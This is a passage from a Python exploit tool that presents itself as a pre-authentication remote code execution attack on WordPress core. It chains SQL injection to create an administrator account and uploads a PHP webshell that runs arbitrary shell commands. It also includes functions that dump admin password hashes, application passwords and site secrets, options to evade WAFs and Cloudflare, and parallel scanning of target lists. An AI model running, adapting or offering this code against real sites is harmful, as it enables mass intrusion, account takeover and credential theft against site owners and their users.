        # cleanup PHP (runs in WP context inside the webshell, after the command output is
        # captured): delete the created admin + its meta, drop the seeded oembed_cache rows.
        # Always runs -- the PoC never leaves an account or seeded rows behind.
        ids_php = ",".join(str(int(i)) for i in (oembed_ids or []))
        clean_php = ""
        if login:
            clean_php = (
                "      require_once ABSPATH . 'wp-admin/includes/user.php';\n"
                f"      $u = get_user_by('login', '{login}');\n"
                "      if ($u) { wp_delete_user($u->ID); }\n"
                f"      foreach (array({ids_php}) as $pid) {{ wp_delete_post((int)$pid, true); }}\n"
            )
        code = (
            "<?php\n"
            f"/*\nPlugin Name: helper-{tag}\n*/\n"
            "add_action('rest_api_init', function () {\n"
            f"  register_rest_route('h{tag}/v1', '/{route}', [\n"
            "    'methods' => 'POST', 'permission_callback' => '__return_true',\n"
            "    'callback' => function ($q) {\n"
            "      $cmd = base64_decode((string) $q->get_param('x'));\n"
            "      $out = [];\n"
            "      exec($cmd . ' 2>&1', $out, $rc);\n"
            f"      $resp = ['tag' => '{stamp}', 'rc' => $rc, 'data' => implode(\"\\n\", $out)];\n"
            "      require_once ABSPATH . 'wp-admin/includes/plugin.php';\n"
            "      $d = dirname(__FILE__);\n"
            "      deactivate_plugins(plugin_basename(__FILE__), true); @unlink(__FILE__); @rmdir($d);\n"
            f"{clean_php}"
            "      return $resp;\n"
            "    },\n"
            "  ]);\n"
            "});\n"
        ).encode()

        bundle = io.BytesIO()
        with zipfile.ZipFile(bundle, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr(f"helper-{tag}/helper-{tag}.php", code)

        form = self._open("/wp-admin/plugin-install.php?tab=upload")
        token = re.search(r'name="_wpnonce"\s+value="([0-9a-f]+)"', form)
        if not token:
            raise RuntimeError("could not read the plugin-upload nonce")
        sep = "b" + secrets.token_hex(14)
        parts = [
            f'--{sep}\r\nContent-Disposition: form-data; name="_wpnonce"\r\n\r\n{token.group(1)}\r\n',
            f'--{sep}\r\nContent-Disposition: form-data; name="_wp_http_referer"\r\n\r\n/wp-admin/plugin-install.php?tab=upload\r\n',
            f'--{sep}\r\nContent-Disposition: form-data; name="pluginzip"; filename="helper-{tag}.zip"\r\n'
            "Content-Type: application/zip\r\n\r\n",
        ]
        body = "".join(parts).encode() + bundle.getvalue() + f"\r\n--{sep}--\r\n".encode()
        done = self._open("/wp-admin/update.php?action=upload-plugin", data=body,
                          headers={"Content-Type": f"multipart/form-data; boundary={sep}"})
        link = re.search(r'href="([^"]*plugins\.php\?action=activate[^"]+)"', done)
        if not link:
            raise RuntimeError("plugin did not install / no activation link")
        self._open(urllib.parse.urljoin(f"{self.root}/wp-admin/", unescape(link.group(1))))

        raw = self.ua.open(urllib.request.Request(
            f"{self.root}/index.php?rest_route=/h{tag}/v1/{route}",
            data=json.dumps({"x": base64.b64encode(command.encode()).decode()}).encode(),
            headers={"Content-Type": "application/json"}, method="POST"),
            timeout=self.timeout).read()
        reply = json.loads(raw)
        if reply.get("tag") != stamp:
            raise RuntimeError("webshell handshake mismatch")
        return reply.get("data", "")


def create_admin_and_run(target: WordPressTarget, command: str) -> tuple:
    """Escalate to a new administrator via the oEmbed row-backing, then run `command`.

    Shared by the standalone RCE CLI and the per-primitive PoCs. Returns
    (login, secret, mail, command_output). The webshell ALWAYS cleans up after itself -- it
    self-unlinks AND deletes the created admin + seeded oembed_cache rows, so the PoC never
    leaves a usable account or any seeded data on the target.
    """
    op = Operator(target.root, timeout=target.http_timeout, proxy=target.proxy,
                  user_agent=target.user_agent)
    # pre-flight: don't create an admin we can't use -> avoids leaving cruft on the target
    if not op.login_reachable():
        raise RuntimeError(
            "wp-login.php is not usable (blocked/removed/redirected to SSO or 2FA) -- skipping "
            "admin creation to avoid leaving an unusable account. Pivot to --dump / --user-list "
            "/ --content for read-only extraction (no login needed).")

    login, secret, mail, cached = Exploit(target).hijack()
    print(f"[+] administrator created -> {login} : {secret}   ({mail})")
    print("[*] authenticating and dropping command runner ...")
    if not op.sign_in(login, secret):
        raise RuntimeError("could not authenticate as the new administrator "
                           "(2FA after password? a login plugin gated it?)")
    out = op.implant_and_run(command, login=login, oembed_ids=cached)
    print(f"[*] cleaned up: removed admin '{login}', its meta, {len(cached)} oembed rows, "
          "and the webshell (no persistent footprint)")
    return login, secret, mail, out


def check_target(target: WordPressTarget) -> int:
    """Vulnerability check only -- no injection, no admin, no writes. Prints a verdict and
    returns 0 (vulnerable/RCE-capable), 2 (6.8.x DoS-crash only), or 1 (not vulnerable)."""
    def probe(cond):
        payload = f"0) AND ({cond}) -- x"
        steps = [
            {"method": "GET", "path": target.primer},
            {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": payload})},
            {"method": "GET", "path": "/wp/v2/posts"},
        ]
        try:
            return target._fire(steps, wait=15).decode("utf-8", "replace")
        except urllib.error.URLError as e:
            return f"__unreachable__ {e}"

    body = probe("1=1")
    if body.startswith("__unreachable__"):
        print(f"[-] could not reach target: {body[14:]}")
        return 1
    # get_method fatal = confusion crashes BEFORE the sub-request dispatches (6.8.x) -> query
    # never runs -> genuinely DoS-only, not injectable.
    if "get_method" in body:
        print("[!] DoS-ONLY: the batch confusion CRASHES this target "
              "(WP_Error::get_method fatal) -> WordPress 6.8.x. Not injectable, no RCE.")
        return 2

    # any other fatal (e.g. Pantheon's WP_Error::header, hooked on rest_post_dispatch) happens
    # AFTER the sub-request ran -> the query executed, so blind time-based extraction survives.
    post_dispatch_crash = ("Uncaught" in body or "critical error" in body.lower()
                           or "WP_Error::header" in body)
    cal = target.arm("auto")   # in-band UNION, else X-WP-Total boolean, else time-based SLEEP
    if cal:
        print(f"[+] VULNERABLE: confusion desync + author__not_in SQLi confirmed via {cal}.")
        if post_dispatch_crash:
            print("    [!] a post-dispatch fatal is present (e.g. Pantheon cache mu-plugin) -- the "
                  "response is a 500, so use --oracle time; in-band + create-admin will not work, "
                  "pivot to --oracle time --dump (read hashes) instead.")
        else:
            print("    RCE-capable (WordPress 6.9.0-7.0.1). Run with --exec / --dump to proceed.")
        return 0

    print("[-] NOT vulnerable: the confusion did not desync/inject "
          "(patched 6.8.6 / 6.9.5 / 7.0.2+, or REST/batch access blocked).")
    return 1


def dump_credentials(target: WordPressTarget, oracle: str = "auto", dump_all: bool = False) -> None:
    """Dump admin creds + option secrets. By default only the FIRST administrator (lowest UID) is
    read; pass dump_all=True (--dump all) to read every administrator account. With oracle='auto'
    (default) it prefers fast in-band UNION reads (one request per value, whole string at once, no
    length ceiling) and falls back to the blind oracle per value if the body isn't reflected.
    Passing oracle='bool'/'time' forces that blind bisection instead (no UNION). Read-only -- the
    pivot when create-admin is walled (e.g. Paid Memberships Pro blocking the changeset re-entrancy)."""
    ex = Exploit(target)
    # arm() already chose the extraction mode (union / bool / time); union only when selected.
    use_union = ex._reflects()
    p = ex._prefix_of()
    rd, rdi = ex.read, ex.read_int
    scope = "all administrators" if dump_all else "first administrator only"

    admin_marker = as_blob('s:13:"administrator";b:1;')
    where = (f"`{p}users` u JOIN `{p}usermeta` m ON m.user_id=u.ID "
             f"WHERE m.meta_key={as_blob(p + 'capabilities')} "
             f"AND LOCATE({admin_marker},m.meta_value)>0")
    apw_sub = (f"COALESCE((SELECT mm.meta_value FROM `{p}usermeta` mm WHERE mm.user_id=u.ID "
               f"AND mm.meta_key={as_blob('_application_passwords')} LIMIT 1),0x2d)")
    row_expr = f"CONCAT_WS(0x7c,u.ID,u.user_login,u.user_email,u.user_pass,{apw_sub})"

    # -- fast path: aggregate the whole dump into ONE request ---------------------------
    if use_union:
        if dump_all:   # GROUP_CONCAT every admin -> can truncate at group_concat_max_len
            maxlen = ex.union_int("SELECT @@group_concat_max_len") or 1024
            admins = ex.union(f"SELECT GROUP_CONCAT({row_expr} SEPARATOR 0x0a) FROM {where}")
            truncated = admins is not None and len(admins) >= maxlen - 4
        else:          # first admin only -> a single row, no aggregation, no truncation risk
            admins = ex.union(f"SELECT {row_expr} FROM {where} ORDER BY u.ID LIMIT 1")
            truncated = False
        opt_list = ",".join(as_blob(o) for o in
                            ("siteurl", "admin_email", "mailserver_pass", "auth_key", "woocommerce_api_key"))
        opts = ex.union(
            f"SELECT GROUP_CONCAT(CONCAT_WS(0x7c,option_name,option_value) SEPARATOR 0x0a) "
            f"FROM `{p}options` WHERE option_name IN ({opt_list})")
        if admins is not None and not truncated:
            rows = [r for r in admins.split("\n") if r]
            print(f"[+] table prefix: {p!r}   (extraction: in-band UNION, 2 requests)")
            print(f"[+] {len(rows)} administrator account(s) [{scope}]:\n")
            for r in rows:
                uid, login, email, phash, apw = (r.split("|", 4) + ["", "", "", "", ""])[:5]
                print(f"  uid {uid}: {login}  <{email}>")
                print(f"    {phash}")
                if apw and apw != "-":
                    print(f"    app-passwords: {apw}")
                print()
            print("[+] secrets from options:")
            for line in (opts or "").split("\n"):
                if "|" in line:
                    name, _, val = line.partition("|")
                    print(f"    {name} = {val}")
            return
        print("[!] GROUP_CONCAT looks truncated (group_concat_max_len) -- per-row fallback")

    # -- per-row path: in-band UNION per value, or blind oracle -------------------------
    method = "in-band UNION" if use_union else f"blind oracle ({target.mode})"
    print(f"[+] table prefix: {p!r}   (extraction: {method})")
    n = rdi(f"SELECT COUNT(*) FROM {where}") if dump_all else 1
    print(f"[+] {n} administrator account(s) [{scope}]:\n")
    for i in range(n):
        row = rd(f"SELECT CONCAT_WS(0x7c, u.ID, u.user_login, u.user_email, u.user_pass) "
                 f"FROM {where} ORDER BY u.ID LIMIT 1 OFFSET {i}") or ""
        uid, login, email, phash = (row.split("|", 3) + ["", "", "", ""])[:4]
        print(f"  uid {uid}: {login}  <{email}>")
        print(f"    {phash}")   # $wp$2y$/$P$/$2y$ -> feed to hashcat (-m 3200 phpass, or WP bcrypt)
        apw = rd(f"SELECT meta_value FROM `{p}usermeta` WHERE user_id={uid or 0} "
                 f"AND meta_key={as_blob('_application_passwords')} LIMIT 1")
        if apw:
            print(f"    app-passwords: {apw}")
        print()

    print("[+] secrets from options:")
    for opt in ("siteurl", "admin_email", "mailserver_pass", "auth_key", "woocommerce_api_key"):
        v = rd(f"SELECT option_value FROM `{p}options` WHERE option_name={as_blob(opt)} LIMIT 1", 200)
        if v:
            print(f"    {opt} = {v}")


def enumerate_users(target: WordPressTarget) -> None:
    """Elevated in-band user enumeration -- reads the full user table (logins, emails, roles)
    from the reflected batch body. No admin created, no blind extraction; bypasses 2FA and
    Stop-User-Enumeration (the read runs as an admin, in-band). Uses the SQLi for elevation."""
    users = Exploit(target).list_users()
    if not users:
        print("[-] no users recovered (elevation/reflection failed on this target)")
        return
    print(f"[+] {len(users)} user account(s) (in-band, context=edit):\n")
    for u in users:
        roles = ",".join(u.get("roles") or []) or "?"
        print(f"  uid {u.get('id')}: {u.get('slug') or u.get('username')}  "
              f"<{u.get('email') or '?'}>  [{roles}]")
        reg = u.get("registered_date")
        if reg:
            print(f"    registered: {reg}")


def dump_content(target: WordPressTarget, full: bool = False) -> None:
    """Elevated in-band content dump -- reads every batchable post type at status=any so
    private/draft/pending/trashed pages, posts and CPTs come back in the reflected body.
    No admin created, no blind extraction; clears 2FA (no interactive login)."""
    data = Exploit(target).read_content()
    if not data:
        print("[-] no content recovered (elevation/reflection failed, or no batchable types)")
        return
    total = sum(len(v) for v in data.values())
    print(f"[+] {total} item(s) across {len(data)} content type(s) "
          f"(in-band, status=any, context=edit):\n")
    for base, items in data.items():
        nonpub = [i for i in items if i.get("status") != "publish"]
        print(f"  == /wp/v2/{base}  ({len(items)} item(s), {len(nonpub)} non-public) ==")
        for it in items:
            title = it.get("title")
            if isinstance(title, dict):
                title = title.get("raw") or title.get("rendered")
            print(f"    id {it.get('id')}  [{it.get('status')}]  author={it.get('author')}"
                  f"  {title!r}")
            link = it.get("link")
            if link:
                print(f"        {link}")
            if full:
                body = it.get("content")
                if isinstance(body, dict):
                    body = body.get("raw") or body.get("rendered")
                if body:
                    flat = re.sub(r"\s+", " ", str(body)).strip()
                    print(f"        {flat[:800]}")
        print()


def run(argv=None) -> int:
    cli = argparse.ArgumentParser(description="WordPress core pre-auth RCE (CVE-2026-63030 + -60137)")
    cli.add_argument("url", nargs="?", help="target base URL, e.g. http://127.0.0.1:8182")
    cli.add_argument("-f", "--file", metavar="FILE",
                     help="read targets from FILE (one URL per line; # comments and blanks ignored)")
    cli.add_argument("--exec", dest="cmd", metavar="CMD", help="shell command to run on the host")
    cli.add_argument("--proxy", metavar="URL",
                     help="route all traffic through a proxy, e.g. http://127.0.0.1:8080 (Burp)")
    cli.add_argument("--oracle", choices=("auto", "union", "bool", "time"), default="auto",
                     help="extraction mode: auto tries in-band UNION (whole-value read), then the "
                          "X-WP-Total boolean oracle, then time-based SLEEP -- and STOPS at "
                          "the first that works (if UNION reflects, the boolean oracles are never "
                          "probed). Force one with union/bool/time.")
    cli.add_argument("--threads", type=int, default=5, metavar="N",
                     help="concurrent extraction probes *within* one target (default 5; 1 = sequential)")
    cli.add_argument("--target-threads", type=int, default=1, metavar="N",
                     help="scan N targets from -f concurrently (default 1; host-level parallelism)")
    cli.add_argument("--verbose", "-v", action="store_true",
                     help="dump raw batch sub-responses at the seed/escalation steps (debugging)")
    cli.add_argument("--impersonate", type=int, metavar="UID",
                     help="force impersonating this user id instead of the first administrator")
    cli.add_argument("--donor", choices=("widgets", "categories", "tags"), default="widgets",
                     help="confusion donor route carrying the payload (default widgets; switch if it 500s)")
    cli.add_argument("--per-page", type=int, default=-1, metavar="N",
                     help="forge per_page: -1 or a large positive (e.g. 500) both return all rows; "
                          "use a large positive if the target 500s on -1")
    cli.add_argument("--embed-base", metavar="URL",
                     help="override the oembed URL base (e.g. a foreign URL to avoid a self-embed loopback)")
    cli.add_argument("--check", action="store_true",
                     help="only check if the target is vulnerable (no injection/admin/writes) and exit")
    cli.add_argument("--dump", nargs="?", const="one", default=None, metavar="all",
                     help="don't create an admin: dump the first administrator's UID/login/hash + "
                          "option secrets. Add 'all' (--dump all) to dump every administrator account")
    cli.add_argument("--user-list", dest="user_list", action="store_true",
                     help="don't create an admin: elevated in-band read of the full user table "
                          "(logins/emails/roles) from the reflected batch body -- fast, no blind "
                          "oracle, bypasses 2FA and Stop-User-Enumeration (still uses SQLi to elevate)")
    cli.add_argument("--content", nargs="?", const="", default=None, metavar="full",
                     help="don't create an admin: elevated in-band read of every batchable post "
                          "type at status=any -- dumps private/draft/pending pages, posts and CPTs "
                          "(no login, bypasses 2FA). Add 'full' (--content full) to also print each "
                          "item's raw body")
    cli.add_argument("--form", action="store_true",
                     help="send the batch as multipart/form-data body (rest_route in body, clean "
                          "URL) instead of JSON -- evades WAF rules matching ?rest_route=")
    cli.add_argument("--permalink", nargs="?", const="wp-json", default=None, metavar="PREFIX",
                     help="route via the pretty-permalink path /<PREFIX>/batch/v1 (default wp-json) "
                          "with a JSON body -- no ?rest_route= in the URL (bypass Cloudflare rules) "
                          "AND payload stays out of $_POST (bypass Cerber's scanner). Needs pretty "
                          "permalinks. Tip: use --permalink index.php/wp-json to reach REST via "
                          "PATH_INFO (/index.php/wp-json/batch/v1) -- the path no longer starts "
                          "with /wp-json, so it evades WAF/CF rules anchored on that prefix (works "
                          "wherever the server passes PATH_INFO to index.php, incl. plain permalinks)")
    cli.add_argument("--dummy", type=int, default=0, metavar="N",
                     help="prepend N bytes of junk to overflow a WAF's inspection buffer ahead of "
                          "the payload. Placed in the request BODY (JSON junk key, --form field, or "
                          "permalink JSON) -- N can be large with no URL-length limit")
    cli.add_argument("--users-route", default="/wp/v2/users", metavar="PATH",
                     help="path for the create-user calls; WP routes case-insensitively and strips "
                          "?query, so e.g. /wp/v2/Users or /wp/v2/users?_=1 evades a WAF that blocks it")
    cli.add_argument("--user-agent", dest="user_agent", metavar="UA",
                     help="pin the User-Agent header (default: a random realistic browser UA per "
                          "run; the stock Python-urllib UA is never sent)")
    cli.add_argument("--primer", default=BROKEN_PATH, metavar="PATH",
                     help="malformed sub-request path that desyncs the batch matcher "
                          f"(default {BROKEN_PATH!r}); e.g. try 'http:///' or '///' if a WAF "
                          "fingerprints the default")
    cli.add_argument("--prefix", metavar="PFX",
                     help="force the table prefix (e.g. wp_) instead of auto-resolving -- needed on "
                          "shared DBs with multiple installs or a non-standard prefix")
    cli.add_argument("--timeout", type=float, default=30.0)
    ns = cli.parse_args(argv)

    # build the target list: --file (one URL per line) or the positional url
    if ns.file:
        with open(ns.file) as fh:
            targets = [ln.strip() for ln in fh if ln.strip() and not ln.lstrip().startswith("#")]
        if not targets:
            print(f"[-] no targets in {ns.file}")
            return 2
    elif ns.url:
        targets = [ns.url]
    else:
        cli.error("provide a target URL or -f/--file")

    n = len(targets)
    rc = 0

    # host-level parallelism: scan several targets at once, buffering each host's
    # output so the blocks don't interleave.
    if n > 1 and ns.target_threads > 1:
        sys.stdout = _TeeLocal(sys.stdout)

        def work(u):
            _tls.buf = io.StringIO()
            r = _run_one_safe(u, ns)
            out, _tls.buf = _tls.buf.getvalue(), None
            return u, r, out

        done = 0
        with ThreadPoolExecutor(max_workers=ns.target_threads) as ex:
            for fut in as_completed([ex.submit(work, u) for u in targets]):
                u, r, out = fut.result()
                done += 1
                print(f"\n===== [{done}/{n}] {u} =====\n{out}", end="")
                rc = rc or r
        return rc

    # sequential
    for i, url in enumerate(targets):
        if n > 1:
            print(f"\n===== [{i + 1}/{n}] {url} =====")
        rc = rc or _run_one_safe(url, ns)
    return rc


_tls = threading.local()


class _TeeLocal:
    """stdout proxy: writes to a per-thread buffer when one is set (concurrent target scan),
    otherwise to the real stream. Keeps each host's output as one clean block."""
    def __init__(self, real):
        self._real = real

    def write(self, s):
        buf = getattr(_tls, "buf", None)
        return (buf if buf is not None else self._real).write(s)

    def flush(self):
        buf = getattr(_tls, "buf", None)
        (buf if buf is not None else self._real).flush()

    def __getattr__(self, name):
        return getattr(self._real, name)


def _run_one_safe(url: str, ns) -> int:
    """_run_one with per-target error isolation -- one bad host never aborts the sweep."""
    try:
        return _run_one(url, ns)
    except (urllib.error.URLError, RuntimeError, OSError) as err:
        print(f"[-] {url}: {err}")
        return 1
    except KeyboardInterrupt:
        raise
    except Exception as err:  # noqa: BLE001
        print(f"[-] {url}: unexpected error: {err}")
        return 1


def _run_one(url: str, ns) -> int:
    """Run the requested action against a single target. Returns a process-style rc."""
    tgt = WordPressTarget(url, http_timeout=ns.timeout, proxy=ns.proxy,
                          threads=ns.threads, verbose=ns.verbose, user_agent=ns.user_agent)
    tgt.impersonate = ns.impersonate
    tgt.donor = ns.donor
    tgt.per_page = ns.per_page
    tgt.embed_base = ns.embed_base
    tgt.form = ns.form
    tgt.permalink = ns.permalink
    tgt.dummy = ns.dummy
    tgt.users_route = ns.users_route
    tgt.prefix = ns.prefix
    tgt.primer = ns.primer
    if ns.check:
        return check_target(tgt)
    cal = tgt.arm(ns.oracle)
    if not cal:
        print("[-] target does not appear vulnerable")
        return 1
    print(f"[+] injectable via {cal}")
    if ns.dump is not None:
        dump_credentials(tgt, oracle=ns.oracle, dump_all=(ns.dump == "all"))
        return 0
    if ns.user_list:
        enumerate_users(tgt)
        return 0
    if ns.content is not None:           # --content [full]
        dump_content(tgt, full=(ns.content == "full"))
        return 0
    if not ns.cmd:
        return 0

    print("[*] fabricating oembed caches + elevation graph, minting administrator ...")
    login, _secret, _mail, result = create_admin_and_run(tgt, ns.cmd)
    print(f"[+] command output ({login}):\n")
    print(result)
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(run())
    except (urllib.error.URLError, RuntimeError, OSError) as err:
        print(f"[-] {err}")
        raise SystemExit(1)
    except KeyboardInterrupt:
        raise SystemExit(130)
